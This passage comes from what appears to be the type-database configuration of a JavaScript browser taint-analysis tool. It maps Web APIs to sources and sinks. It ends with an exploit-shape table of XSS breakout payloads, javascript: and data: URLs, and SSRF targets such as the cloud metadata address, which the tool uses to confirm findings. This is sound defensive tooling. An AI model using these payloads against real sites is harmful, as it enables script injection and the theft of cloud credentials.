        createObjectURL: { args: [{}], returnType: 'String', preservesLabelsFromArg: 0 },
        revokeObjectURL: { args: [{}] },
        parse:           { args: [{}, {}], returnType: 'URL' },
        canParse:        { args: [{}, {}], returnType: 'Boolean' },
      },
    },
    GlobalBlobCtor: {
      construct: { returnType: 'Blob', preservesLabelsFromArg: 0 },
    },
    GlobalFileCtor: {
      construct: { returnType: 'File', preservesLabelsFromArg: 0 },
    },
    GlobalImportScripts: {
      call: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        restSink: { sink: 'url', severity: 'high', exploit: 'url-script' },
        effect: { kind: 'resource-load', resourceType: 'script', allArgs: true },
      },
    },
    GlobalImport: {
      call: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        returnType: 'Promise',
        effect: { kind: 'resource-load', resourceType: 'script', urlArg: 0 },
      },
    },
    GlobalURLSearchParamsCtor: {
      construct: { returnType: 'URLSearchParams' },
    },
    // URL instances — props carry the `url` label because
    // constructing a URL from any string doesn't sanitize it.
    URL: {
      props: {
        href:     { source: 'url', readType: 'String' },
        hash:     { source: 'url', readType: 'String' },
        search:   { source: 'url', readType: 'String' },
        pathname: { source: 'url', readType: 'String' },
        host:     { source: 'url', readType: 'String' },
        hostname: { source: 'url', readType: 'String' },
        origin:   { source: 'url', readType: 'String' },
        port:     { source: 'url', readType: 'String' },
        protocol: { source: 'url', readType: 'String' },
        searchParams: { readType: 'URLSearchParams', delivery: 'location-search' },
      },
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        toJSON:   { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
      },
    },
    // URLSearchParams: iterating / reading query-string
    // values produces url-labelled strings.
    URLSearchParams: {
      props: {
        size: { readType: 'Number' },
      },
      methods: {
        get:      { source: 'url', returnType: 'String', nullable: true, delivery: 'location-search' },
        getAll:   { source: 'url', delivery: 'location-search' },
        keys:     {},
        values:   { source: 'url', delivery: 'location-search' },
        entries:  { source: 'url', delivery: 'location-search' },
        has:      {},
        set:      {},
        append:   {},
        delete:   {},
        sort:     {},
        forEach:  { args: [{}], callbackArgs: [0] },
        toString: { source: 'url', returnType: 'String', delivery: 'location-search' },
      },
    },
    // Blob / File: opaque file content.
    Blob: {
      methods: {
        text:        { source: 'file', returnType: 'Promise', innerType: 'String' },
        arrayBuffer: { source: 'file', returnType: 'Promise', innerType: 'ArrayBuffer' },
        bytes:       { source: 'file', returnType: 'Promise', innerType: 'Uint8Array' },
        stream:      { source: 'file', returnType: 'ReadableStream' },
        slice:       { returnType: 'Blob', preservesLabelsFromReceiver: true },
      },
    },
    File: {
      extends: 'Blob',
      props: {
        name:         { source: 'file', readType: 'String' },
        lastModified: {},
      },
    },
    FileList: {
      iteratesType: 'File',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item: { returnType: 'File' },
      },
    },
    // FormData: form submission payload.
    FormData: {
      methods: {
        get:    { source: 'postMessage', returnType: 'String', nullable: true },
        getAll: { source: 'postMessage' },
        has:    {},
        keys:   {},
        values: { source: 'postMessage' },
        entries:{ source: 'postMessage' },
        forEach:{ args: [{}], callbackArgs: [0] },
        append: {}, set: {}, delete: {},
      },
    },
    GlobalFormDataCtor: {
      construct: { returnType: 'FormData' },
    },
    // Headers: HTTP header access. Response headers carry
    // server-controlled data so they're network-labelled.
    Headers: {
      methods: {
        get:    { source: 'network', returnType: 'String', nullable: true },
        has:    {},
        keys:   {},
        values: { source: 'network' },
        entries:{ source: 'network' },
        forEach:{ args: [{}], callbackArgs: [0] },
        append: {}, set: {}, delete: {},
      },
    },
    GlobalHeadersCtor: {
      construct: { returnType: 'Headers' },
    },
    // BroadcastChannel: cross-tab messaging, equivalent to
    // window.postMessage from a security standpoint.
    BroadcastChannel: {
      extends: 'EventTarget',
      props: {
        name: { readType: 'String' },
      },
      methods: {
        postMessage: { args: [{}] },
        close: {},
      },
    },
    GlobalBroadcastChannelCtor: {
      construct: { returnType: 'BroadcastChannel' },
    },
    // MessagePort: postMessage channel.
    MessagePort: {
      extends: 'EventTarget',
      methods: {
        postMessage: { args: [{}] },
        start: {}, close: {},
      },
    },
    // Worker / SharedWorker / ServiceWorker: postMessage channels.
    Worker: {
      extends: 'EventTarget',
      methods: {
        postMessage: { args: [{}] },
        terminate: {},
      },
    },
    GlobalWorkerCtor: {
      construct: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        returnType: 'Worker',
        effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
      },
    },
    IDBObjectStore: {
      methods: {
        get: { source: 'storage' },
        put: {},
        add: {},
        delete: {},
      },
    },
    Cache: {
      methods: {
        match:    { source: 'storage', returnType: 'Promise', innerType: 'Response' },
        matchAll: { source: 'storage', returnType: 'Promise', innerType: 'Array' },
        add:      { args: [{ sink: 'url', severity: 'high' }], returnType: 'Promise', effect: { kind: 'network-request', transport: 'Cache.add', urlArg: 0 } },
        addAll:   { args: [{}], returnType: 'Promise', effect: { kind: 'network-request', transport: 'Cache.addAll', urlArg: 0, urlArray: true } },
        put:      { returnType: 'Promise' },
        delete:   { returnType: 'Promise', innerType: 'Boolean' },
        keys:     { returnType: 'Promise', innerType: 'Array' },
      },
    },
    CacheStorage: {
      methods: {
        match:  { source: 'storage', returnType: 'Promise', innerType: 'Response' },
        open:   { returnType: 'Promise', innerType: 'Cache' },
        has:    { returnType: 'Promise', innerType: 'Boolean' },
        delete: { returnType: 'Promise', innerType: 'Boolean' },
        keys:   { returnType: 'Promise', innerType: 'Array' },
      },
    },
    GlobalResponseCtor: {
      builtinName: 'Response',
      construct: { returnType: 'Response' },
      methods: {
        json:     { returnType: 'Response' },
        error:    { returnType: 'Response' },
        redirect: { args: [{ sink: 'navigation', severity: 'medium', exploit: 'url-javascript-scheme' }, {}], returnType: 'Response' },
      },
    },
    Worklet: {
      extends: 'Object',
      methods: {
        addModule: {
          args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
          returnType: 'Promise',
          effect: { kind: 'resource-load', resourceType: 'script', urlArg: 0 },
        },
      },
    },
    GlobalCSS: {
      builtinName: 'CSS',
      props: {
        paintWorklet:     { readType: 'Worklet' },
        layoutWorklet:    { readType: 'Worklet' },
        animationWorklet: { readType: 'Worklet' },
      },
      methods: {
        escape:   { returnType: 'String', sanitizer: true, sanitizes: ['@cssEscape'] },
        supports: { returnType: 'Boolean' },
      },
    },
    AudioContext: {
      extends: 'EventTarget',
      props: {
        audioWorklet: { readType: 'Worklet' },
      },
    },
    GlobalAudioContextCtor: {
      builtinName: 'AudioContext',
      construct: { returnType: 'AudioContext' },
    },
    CookieListItem: {
      extends: 'Object',
      props: {
        name:     { source: 'cookie', delivery: 'cookie', readType: 'String' },
        value:    { source: 'cookie', delivery: 'cookie', readType: 'String' },
        domain:   { readType: 'String', nullable: true },
        path:     { readType: 'String' },
        expires:  { readType: 'Number', nullable: true },
        secure:   { readType: 'Boolean' },
        sameSite: { readType: 'String' },
      },
    },
    CookieStore: {
      extends: 'EventTarget',
      methods: {
        get:    { source: 'cookie', delivery: 'cookie', returnType: 'Promise', innerType: 'CookieListItem' },
        getAll: { source: 'cookie', delivery: 'cookie', returnType: 'Promise', innerType: 'Array' },
        set:    { returnType: 'Promise', invalidatesSource: ['cookie'] },
        delete: { returnType: 'Promise', invalidatesSource: ['cookie'] },
      },
    },
    URLPatternComponentResult: {
      extends: 'Object',
      props: {
        input:  { readType: 'String' },
        groups: { readType: 'Object' },
      },
    },
    URLPatternResult: {
      extends: 'Object',
      props: {
        inputs:   { readType: 'Array' },
        protocol: { readType: 'URLPatternComponentResult' },
        username: { readType: 'URLPatternComponentResult' },
        password: { readType: 'URLPatternComponentResult' },
        hostname: { readType: 'URLPatternComponentResult' },
        port:     { readType: 'URLPatternComponentResult' },
        pathname: { readType: 'URLPatternComponentResult' },
        search:   { readType: 'URLPatternComponentResult' },
        hash:     { readType: 'URLPatternComponentResult' },
      },
    },
    URLPattern: {
      extends: 'Object',
      props: {
        protocol:        { readType: 'String' },
        username:        { readType: 'String' },
        password:        { readType: 'String' },
        hostname:        { readType: 'String' },
        port:            { readType: 'String' },
        pathname:        { readType: 'String' },
        search:          { readType: 'String' },
        hash:            { readType: 'String' },
        hasRegExpGroups: { readType: 'Boolean' },
      },
      methods: {
        test: { returnType: 'Boolean' },
        exec: { returnType: 'URLPatternResult', nullable: true, preservesLabelsFromArg: 0 },
      },
    },
    GlobalURLPatternCtor: {
      builtinName: 'URLPattern',
      construct: { returnType: 'URLPattern' },
    },
    GlobalImageCtor: {
      construct: { returnType: 'HTMLImageElement' },
    },
    GlobalAudioCtor: {
      construct: {
        returnType: 'HTMLAudioElement',
        effect: { kind: 'resource-load', resourceType: 'media', urlArg: 0 },
      },
    },
    GlobalWindowCtor:              { builtinName: 'Window',              prototypeName: 'Window' },
    GlobalDocumentFragmentCtor:    { builtinName: 'DocumentFragment',    prototypeName: 'DocumentFragment', construct: { returnType: 'DocumentFragment' } },
    GlobalShadowRootCtor:          { builtinName: 'ShadowRoot',          prototypeName: 'ShadowRoot' },
    GlobalNodeCtor:                { builtinName: 'Node',                prototypeName: 'Node' },
    GlobalCharacterDataCtor:       { builtinName: 'CharacterData',       prototypeName: 'CharacterData' },
    GlobalTextCtor:                { builtinName: 'Text',                prototypeName: 'Text',             construct: { returnType: 'Text' } },
    GlobalCommentCtor:             { builtinName: 'Comment',             prototypeName: 'Comment',          construct: { returnType: 'Comment' } },
    GlobalElementCtor:             { builtinName: 'Element',             prototypeName: 'Element' },
    GlobalHTMLElementCtor:         { builtinName: 'HTMLElement',         prototypeName: 'HTMLElement',         construct: { returnType: 'HTMLElement' } },
    GlobalHTMLIFrameElementCtor:   { builtinName: 'HTMLIFrameElement',   prototypeName: 'HTMLIFrameElement',   construct: { returnType: 'HTMLIFrameElement' } },
    GlobalHTMLCanvasElementCtor:   { builtinName: 'HTMLCanvasElement',   prototypeName: 'HTMLCanvasElement',   construct: { returnType: 'HTMLCanvasElement' } },
    GlobalHTMLScriptElementCtor:   { builtinName: 'HTMLScriptElement',   prototypeName: 'HTMLScriptElement',   construct: { returnType: 'HTMLScriptElement' } },
    GlobalHTMLAnchorElementCtor:   { builtinName: 'HTMLAnchorElement',   prototypeName: 'HTMLAnchorElement',   construct: { returnType: 'HTMLAnchorElement' } },
    GlobalHTMLImageElementCtor:    { builtinName: 'HTMLImageElement',    prototypeName: 'HTMLImageElement',    construct: { returnType: 'HTMLImageElement' } },
    GlobalHTMLInputElementCtor:    { builtinName: 'HTMLInputElement',    prototypeName: 'HTMLInputElement',    construct: { returnType: 'HTMLInputElement' } },
    GlobalHTMLTextAreaElementCtor: { builtinName: 'HTMLTextAreaElement', prototypeName: 'HTMLTextAreaElement', construct: { returnType: 'HTMLTextAreaElement' } },
    GlobalHTMLSelectElementCtor:   { builtinName: 'HTMLSelectElement',   prototypeName: 'HTMLSelectElement',   construct: { returnType: 'HTMLSelectElement' } },
    GlobalHTMLOptionElementCtor:   { builtinName: 'HTMLOptionElement',   prototypeName: 'HTMLOptionElement',   construct: { returnType: 'HTMLOptionElement' } },
    FontFace: {
      extends: 'Object',
      props: {
        family:  { readType: 'String' },
        status:  { readType: 'String' },
        loaded:  { readType: 'Promise', innerType: 'FontFace' },
      },
      methods: {
        load: { returnType: 'Promise', innerType: 'FontFace' },
      },
    },
    GlobalFontFaceCtor: {
      construct: {
        returnType: 'FontFace',
        effect: { kind: 'resource-load', resourceType: 'font', cssUrlArg: 1 },
      },
    },
    GlobalRequestCtor: {
      construct: {
        returnType: 'Request',
      },
    },
    SharedWorker: {
      extends: 'EventTarget',
    },
    GlobalSharedWorkerCtor: {
      construct: {
        returnType: 'SharedWorker',
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }, {}],
        effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
      },
    },
    MessageChannel: {
      props: {
        port1: { readType: 'MessagePort' },
        port2: { readType: 'MessagePort' },
      },
    },
    GlobalMessageChannelCtor: {
      construct: { returnType: 'MessageChannel' },
    },
    TrustedTypePolicyFactory: {
      props: {
        emptyHTML:     { readType: 'TrustedHTML' },
        emptyScript:   { readType: 'TrustedScript' },
        defaultPolicy: { readType: 'TrustedTypePolicy' },
      },
      methods: {
        createPolicy: { args: [{}, {}], returnType: 'TrustedTypePolicy', effect: { kind: 'trusted-types-policy', nameArg: 0 } },
        isHTML:       { args: [{}], returnType: 'Boolean' },
        isScript:     { args: [{}], returnType: 'Boolean' },
        isScriptURL:  { args: [{}], returnType: 'Boolean' },
      },
    },
    TrustedTypePolicy: {
      props: {
        name: { readType: 'String' },
      },
      methods: {
        createHTML:      { args: [{}], returnType: 'TrustedHTML',      preservesLabelsFromArg: 0 },
        createScript:    { args: [{}], returnType: 'TrustedScript',    preservesLabelsFromArg: 0 },
        createScriptURL: { args: [{}], returnType: 'TrustedScriptURL', preservesLabelsFromArg: 0 },
      },
    },
    TrustedHTML: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
    },
    TrustedScript: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
    },
    TrustedScriptURL: {
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
    },
    SVGAnimatedString: {
      props: {
        baseVal: { readType: 'String' },
        animVal: { readType: 'String' },
      },
    },
    SVGElement: {
      extends: 'Element',
      props: {
        className:       { readType: 'SVGAnimatedString' },
        ownerSVGElement: { readType: 'SVGElement', nullable: true },
        viewportElement: { readType: 'SVGElement', nullable: true },
      },
    },
    SVGUseElement: {
      extends: 'SVGElement',
      props: {
        href: { readType: 'String' },
      },
    },
    SVGImageElement: {
      extends: 'SVGElement',
      props: {
        href: { readType: 'String' },
      },
    },
    SVGFEImageElement: {
      extends: 'SVGElement',
      props: {
        href: { readType: 'String' },
      },
    },
  },

  // Browser-specific root bindings (ES & shared-Web roots live in es-typedb.js).
  roots: {
    location:       'Location',
    window:         'Window',
    document:       'Document',
    navigator:      'Navigator',
    history:        'History',
    navigation:     'Navigation',
    performance:    'Performance',
    trustedTypes:   'TrustedTypePolicyFactory',
    localStorage:   'Storage',
    sessionStorage: 'SessionStorage',
    top:            'Window',
    parent:         'Window',
    opener:         'Window',
    self:           'Window',
    frames:         'Window',
    globalThis:     'Window',

    setTimeout:       'GlobalSetTimeout',
    setInterval:      'GlobalSetInterval',
    importScripts:    'GlobalImportScripts',
    import:           'GlobalImport',
    fetch:            'GlobalFetch',
    getComputedStyle: 'GlobalGetComputedStyle',
    getSelection:     'GlobalGetSelection',
    matchMedia:       'GlobalMatchMedia',
    reportError:      'GlobalReportError',
    MutationObserver: 'GlobalMutationObserverCtor',
    customElements:   'CustomElementRegistry',
    CustomElementRegistry: 'GlobalCustomElementRegistryCtor',
    Request:          'GlobalRequestCtor',
    Response:         'GlobalResponseCtor',
    Image:            'GlobalImageCtor',
    Audio:            'GlobalAudioCtor',
    FontFace:         'GlobalFontFaceCtor',
    Blob:             'GlobalBlobCtor',
    File:             'GlobalFileCtor',
    Document:            'GlobalDocumentCtor',
    Window:              'GlobalWindowCtor',
    DocumentFragment:    'GlobalDocumentFragmentCtor',
    ShadowRoot:          'GlobalShadowRootCtor',
    Node:                'GlobalNodeCtor',
    CharacterData:       'GlobalCharacterDataCtor',
    Text:                'GlobalTextCtor',
    Comment:             'GlobalCommentCtor',
    Element:             'GlobalElementCtor',
    HTMLElement:         'GlobalHTMLElementCtor',
    HTMLIFrameElement:   'GlobalHTMLIFrameElementCtor',
    HTMLCanvasElement:   'GlobalHTMLCanvasElementCtor',
    HTMLScriptElement:   'GlobalHTMLScriptElementCtor',
    HTMLAnchorElement:   'GlobalHTMLAnchorElementCtor',
    HTMLImageElement:    'GlobalHTMLImageElementCtor',
    HTMLInputElement:    'GlobalHTMLInputElementCtor',
    HTMLTextAreaElement: 'GlobalHTMLTextAreaElementCtor',
    HTMLSelectElement:   'GlobalHTMLSelectElementCtor',
    HTMLOptionElement:   'GlobalHTMLOptionElementCtor',
    XMLHttpRequest:      'GlobalXMLHttpRequestCtor',
    FileReader:          'GlobalFileReaderCtor',
    WebSocket:           'GlobalWebSocketCtor',
    EventSource:         'GlobalEventSourceCtor',
    WebTransport:        'GlobalWebTransportCtor',
    DOMParser:           'GlobalDOMParserCtor',
    CSSStyleSheet:       'GlobalCSSStyleSheetCtor',
    CSS:                 'GlobalCSS',
    AudioContext:        'GlobalAudioContextCtor',
    OfflineAudioContext: 'GlobalAudioContextCtor',
    webkitAudioContext:  'GlobalAudioContextCtor',
    URL:                 'GlobalURLCtor',
    URLSearchParams:     'GlobalURLSearchParamsCtor',
    URLPattern:          'GlobalURLPatternCtor',
    cookieStore:         'CookieStore',
    FormData:            'GlobalFormDataCtor',
    Headers:             'GlobalHeadersCtor',
    BroadcastChannel:    'GlobalBroadcastChannelCtor',
    MessageChannel:      'GlobalMessageChannelCtor',
    Worker:              'GlobalWorkerCtor',
    SharedWorker:        'GlobalSharedWorkerCtor',
    caches:              'CacheStorage',
  },

  // createElement(tag) and similar → specific HTMLxElement type.
  tagMap: {
    iframe:   'HTMLIFrameElement',
    script:   'HTMLScriptElement',
    embed:    'HTMLEmbedElement',
    object:   'HTMLObjectElement',
    frame:    'HTMLFrameElement',
    a:        'HTMLAnchorElement',
    area:     'HTMLAreaElement',
    base:     'HTMLBaseElement',
    link:     'HTMLLinkElement',
    meta:     'HTMLMetaElement',
    form:     'HTMLFormElement',
    input:    'HTMLInputElement',
    textarea: 'HTMLTextAreaElement',
    select:   'HTMLSelectElement',
    option:   'HTMLOptionElement',
    button:   'HTMLButtonElement',
    style:    'HTMLStyleElement',
    img:      'HTMLImageElement',
    video:    'HTMLVideoElement',
    audio:    'HTMLAudioElement',
    source:   'HTMLSourceElement',
    track:    'HTMLTrackElement',
    template: 'HTMLTemplateElement',
    canvas:   'HTMLCanvasElement',
    dialog:   'HTMLDialogElement',
  },

  // Sources an unknown callee may have rewritten: after a call whose
  // target the engine cannot resolve, a read of these is not assumed to
  // equal an earlier read in the same job. (`location.*` only changes
  // through the TypeDB-declared mutators or a navigation.)
  sourceInvalidation: {
    byOpaqueCall: ['storage', 'cookie', 'window.name'],
  },

  // Cross-document message origin checks. `label` is the taint label of
  // message data; `originDelivery` is the delivery code of the property
  // holding the sender's origin; `selfOrigin` lists the reads that
  // denote the page's own origin. The engine drops a flow of message
  // data only when the path condition proves the sender origin EQUAL to
  // the page's own origin.
  //
  // `trustConcreteOrigins`: also accept equality with a concrete origin
  // literal or membership in a concrete allowlist of origins. Off by
  // default: a message from a named third-party origin is still input
  // from another party, so the flow is reported with the origin
  // constraint in its path condition (the PoC consumer then states which
  // origin the exploit page must be served from). A deployment that
  // treats its allowlisted origins as trusted turns this on.
  originChecks: {
    label: 'postMessage',
    originDelivery: 'postMessage:origin',
    trustConcreteOrigins: false,
    selfOrigin: [
      { type: 'Location', prop: 'origin' },
      { type: 'Window', prop: 'origin' },
    ],
  },

  // What an `html`-class write means for elements whose content is not
  // parsed as markup: `script.innerHTML = s` sets the script text,
  // `style.innerHTML = s` the style sheet text. Maps the element type
  // to the fact class a value needs to be inert there.
  rawTextElementSinks: {
    HTMLScriptElement: 'code',
    HTMLStyleElement: 'css',
  },

  // Attribute-name sinks: writing these attributes (via
  // `setAttribute(attr, v)` OR a direct attribute-write path)
  // classifies the value under the named sink kind regardless
  // of the concrete element type.
  attrSinks: {
    onclick: 'code', onload: 'code', onerror: 'code',
    onmouseover: 'code', onfocus: 'code', onblur: 'code',
    onsubmit: 'code', onchange: 'code', oninput: 'code',
    onkeydown: 'code', onkeyup: 'code', onkeypress: 'code',
    onmousedown: 'code', onmouseup: 'code', onmousemove: 'code',
    ondblclick: 'code', oncontextmenu: 'code', ondrag: 'code',
    ondrop: 'code', onscroll: 'code', onwheel: 'code',
    ontouchstart: 'code', ontouchend: 'code', ontouchmove: 'code',
    onanimationend: 'code', ontransitionend: 'code',
    src: 'url', href: 'url', srcdoc: 'html',
    action: 'url', formaction: 'url', data: 'url',
    'xlink:href': 'url',
    style: 'css',
  },

  // addEventListener(eventName, fn) → the fn's first param gets this type.
  eventMap: {
    message:      'MessageEvent',
    messageerror: 'MessageEvent',
    hashchange:   'HashChangeEvent',
    popstate:     'PopStateEvent',
    error:        'ErrorEvent',
    storage:      'StorageEvent',
    drop:         'DragEvent',
    dragover:     'DragEvent',
    dragenter:    'DragEvent',
    dragleave:    'DragEvent',
    dragstart:    'DragEvent',
    dragend:      'DragEvent',
    paste:        'ClipboardEvent',
    copy:         'ClipboardEvent',
    cut:          'ClipboardEvent',
    load:         'ProgressEvent',
    loadend:      'ProgressEvent',
    loadstart:    'ProgressEvent',
    progress:     'ProgressEvent',
    click:        'MouseEvent',
    dblclick:     'MouseEvent',
    mousedown:    'MouseEvent',
    mouseup:      'MouseEvent',
    mousemove:    'MouseEvent',
    mouseenter:   'MouseEvent',
    mouseleave:   'MouseEvent',
    mouseover:    'MouseEvent',
    mouseout:     'MouseEvent',
    contextmenu:  'MouseEvent',
    auxclick:     'MouseEvent',
    pointerdown:  'PointerEvent',
    pointerup:    'PointerEvent',
    pointermove:  'PointerEvent',
    pointerenter: 'PointerEvent',
    pointerleave: 'PointerEvent',
    pointerover:  'PointerEvent',
    pointerout:   'PointerEvent',
    pointercancel:'PointerEvent',
    gotpointercapture:  'PointerEvent',
    lostpointercapture: 'PointerEvent',
    wheel:        'WheelEvent',
    keydown:      'KeyboardEvent',
    keyup:        'KeyboardEvent',
    keypress:     'KeyboardEvent',
    input:        'InputEvent',
    beforeinput:  'InputEvent',
    focus:        'FocusEvent',
    blur:         'FocusEvent',
    focusin:      'FocusEvent',
    focusout:     'FocusEvent',
    touchstart:   'TouchEvent',
    touchmove:    'TouchEvent',
    touchend:     'TouchEvent',
    touchcancel:  'TouchEvent',
  },

  // Exploit shape library, keyed by the `exploit` name declared
  // on sink descriptors. Each entry carries an ordered list of
  // `attempts`; a taint-report consumer walks the list building
  // an SMT predicate per attempt and asks Z3 to solve each
  // against the flow's pathFormula ∧ valueFormula. First SAT
  // wins, and the attempt's `payload` is the VALUE that arrives
  // at the sink when the model is realised.
  //
  //   trigger — the SMT predicate shape applied to the flow's
  //             valueFormula. 'contains' / 'equals' / 'prefixof'.
  //   payload — the string that must appear at the sink.
  //
  // Users who want to swap exploit shapes (custom sandbox, new
  // canary, etc.) replace this table via `options.typeDB` —
  // no code change needed.
  exploits: {
    // innerHTML / outerHTML / insertAdjacentHTML: HTML5 parsing
    // deliberately refuses to execute <script> tags injected
    // through these APIs. Attempts use shapes that DO execute:
    // event handlers on image / svg / iframe elements.
    'html-innerHTML': {
      attempts: [
        { name: 'img-onerror',    trigger: 'contains', payload: '<img src=x onerror=alert(1)>' },
        { name: 'svg-onload',     trigger: 'contains', payload: '<svg onload=alert(1)>' },
        { name: 'iframe-srcdoc',  trigger: 'contains', payload: '<iframe srcdoc="<img src=x onerror=alert(1)>"></iframe>' },
        { name: 'attr-breakout',  trigger: 'contains', payload: '" onerror="alert(1)' },
        // Context breakouts. Every candidate is concretely verified by the
        // HTML execution oracle (consumers/poc-oracle.js), so a payload that
        // lands inside an attribute value / raw-text element / comment where
        // it is inert is rejected and the next shape is tried.
        { name: 'attr-close-tag',      trigger: 'contains', payload: '"><img src=x onerror=alert(1)>' },
        { name: 'attr-autofocus',      trigger: 'contains', payload: '" autofocus tabindex=1 onfocus="alert(1)' },
        { name: 'attr-sq-close-tag',   trigger: 'contains', payload: '\'><img src=x onerror=alert(1)>' },
        { name: 'attr-sq-autofocus',   trigger: 'contains', payload: '\' autofocus tabindex=1 onfocus=\'alert(1)' },
        { name: 'attr-unquoted-autofocus', trigger: 'contains', payload: 'x autofocus tabindex=1 onfocus=alert(1) ' },
        { name: 'textarea-breakout',   trigger: 'contains', payload: '</textarea><img src=x onerror=alert(1)>' },
        { name: 'title-breakout',      trigger: 'contains', payload: '</title><img src=x onerror=alert(1)>' },
        { name: 'style-breakout',      trigger: 'contains', payload: '</style><img src=x onerror=alert(1)>' },
        { name: 'noscript-breakout',   trigger: 'contains', payload: '</noscript><img src=x onerror=alert(1)>' },
        { name: 'iframe-breakout',     trigger: 'contains', payload: '</iframe><img src=x onerror=alert(1)>' },
        { name: 'comment-breakout',    trigger: 'contains', payload: '--><img src=x onerror=alert(1)>' },
        { name: 'iframe-js-url',       trigger: 'contains', payload: 'javascript:alert(1)' },
        { name: 'html-squote-arith',   trigger: 'contains', payload: "'-alert(1)-'" },
      ],
    },
    // document.write / writeln: streaming parser; <script> DOES
    // execute. Script tag is the cleanest reproducer.
    'html-document-write': {
      attempts: [
        { name: 'script-tag',  trigger: 'contains', payload: '<script>alert(1)</script>' },
        { name: 'img-onerror', trigger: 'contains', payload: '<img src=x onerror=alert(1)>' },
        { name: 'attr-close-tag',    trigger: 'contains', payload: '"><img src=x onerror=alert(1)>' },
        { name: 'attr-autofocus',    trigger: 'contains', payload: '" autofocus tabindex=1 onfocus="alert(1)' },
        { name: 'attr-sq-close-tag', trigger: 'contains', payload: '\'><img src=x onerror=alert(1)>' },
        { name: 'attr-sq-autofocus', trigger: 'contains', payload: '\' autofocus tabindex=1 onfocus=\'alert(1)' },
        { name: 'attr-unquoted-autofocus', trigger: 'contains', payload: 'x autofocus tabindex=1 onfocus=alert(1) ' },
        { name: 'textarea-breakout', trigger: 'contains', payload: '</textarea><script>alert(1)</script>' },
        { name: 'title-breakout',    trigger: 'contains', payload: '</title><script>alert(1)</script>' },
        { name: 'style-breakout',    trigger: 'contains', payload: '</style><script>alert(1)</script>' },
        { name: 'script-breakout',   trigger: 'contains', payload: '</script><script>alert(1)</script>' },
        { name: 'comment-breakout',  trigger: 'contains', payload: '--><script>alert(1)</script>' },
        { name: 'iframe-js-url',     trigger: 'contains', payload: 'javascript:alert(1)' },
        { name: 'html-squote-arith', trigger: 'contains', payload: "'-alert(1)-'" },
      ],
    },
    // Active SVG / XML documents (`image/svg+xml`, `application/xhtml+xml`,
    // `text/xml`, `application/xml` Blobs). Must be well-formed XML so the
    // XML parser executes the handler/script rather than aborting.
    'svg-xml': {
      attempts: [
        { name: 'svg-onload-xml', trigger: 'contains', payload: '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>' },
        { name: 'svg-script-xml', trigger: 'contains', payload: '<script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>' },
        { name: 'script-tag',     trigger: 'contains', payload: '<script>alert(1)</script>' },
      ],
    },
    // URL-valued sinks (location.href, iframe.src, anchor.href,
    // window.open, etc.). Browser executes only when the value
    // STARTS with `javascript:` — so 'equals' is the tightest
    // constraint. 'data:text/html,...' is a fallback for frames
    // that disallow javascript:.
    'url-javascript-scheme': {
      attempts: [
        { name: 'javascript-url',           trigger: 'equals',         payload: 'javascript:alert(1)' },
        { name: 'javascript-url-comment',   trigger: 'prefixof',       payload: 'javascript:alert(1)//' },
        { name: 'javascript-url-authority', trigger: 'jsUrlAuthority', payload: 'javascript://example.com/%0aalert(1)' },
        { name: 'data-html',                trigger: 'equals',         payload: 'data:text/html,<script>alert(1)</script>' },
      ],
    },
    // script.src loads external JavaScript. The value must be
    // a URL serving a script with the desired side effect. For
    // a PoC we point at a data: URL whose body is the payload.
    'url-script': {
      attempts: [
        { name: 'data-script', trigger: 'equals', payload: 'data:text/javascript,alert(1)' },
      ],
    },
    'ssrf': {
      attempts: [
        { name: 'ssrf-metadata', trigger: 'equals', payload: 'http://169.254.169.254/latest/meta-data/' },
        { name: 'ssrf-loopback', trigger: 'equals', payload: 'http://127.0.0.1/' },
      ],
    },
    // eval / new Function / setTimeout(string). Value must be
    // valid JS. Context-specific breakouts handle embedded string
    // literals, template literals, call arguments, comments, and
    // incomplete backslash-quote escapers; the JS context oracle
    // in consumers/poc-oracle.js prioritizes matching shapes and
    // verifies the synthesized code parses and calls alert(1).
    'js-expression': {
      attempts: [
        { name: 'alert-canary',           trigger: 'equals',   payload: 'alert(1)' },
        { name: 'arg-alert',              trigger: 'contains', payload: 'alert(1)' },
        { name: 'embedded-semi',          trigger: 'contains', payload: ';alert(1);' },
        { name: 'dquote-breakout',        trigger: 'contains', payload: '";alert(1);//' },
        { name: 'squote-breakout',        trigger: 'contains', payload: "';alert(1);//" },
        { name: 'squote-arith-breakout',  trigger: 'contains', payload: "'-alert(1)-'" },
        { name: 'dquote-arith-breakout',  trigger: 'contains', payload: '"-alert(1)-"' },
        { name: 'dquote-call-breakout',   trigger: 'contains', payload: '");alert(1);//' },
        { name: 'squote-call-breakout',   trigger: 'contains', payload: "');alert(1);//" },
        { name: 'tpl-interp-breakout',    trigger: 'contains', payload: '${alert(1)}' },
        { name: 'tpl-close-breakout',     trigger: 'contains', payload: '`;alert(1);//' },
        { name: 'paren-breakout',         trigger: 'contains', payload: ');alert(1);//' },
        { name: 'dquote-bs-bypass',       trigger: 'contains', payload: '\\\\";alert(1);//' },
        { name: 'squote-bs-bypass',       trigger: 'contains', payload: "\\\\';alert(1);//" },
        { name: 'dquote-call-bs-bypass',  trigger: 'contains', payload: '\\\\");alert(1);//' },
        { name: 'squote-call-bs-bypass',  trigger: 'contains', payload: "\\\\');alert(1);//" },
        { name: 'comment-line-breakout',  trigger: 'contains', payload: '\nalert(1)//' },
        { name: 'comment-block-breakout', trigger: 'contains', payload: '*/;alert(1);//' },
      ],
    },
    // CSS injection (`style.textContent`, `el.style.cssText`,
    // `el.style.setProperty`): exfiltration / UI redressing via
    // injected url() rule.
    'css-injection': {
      attempts: [
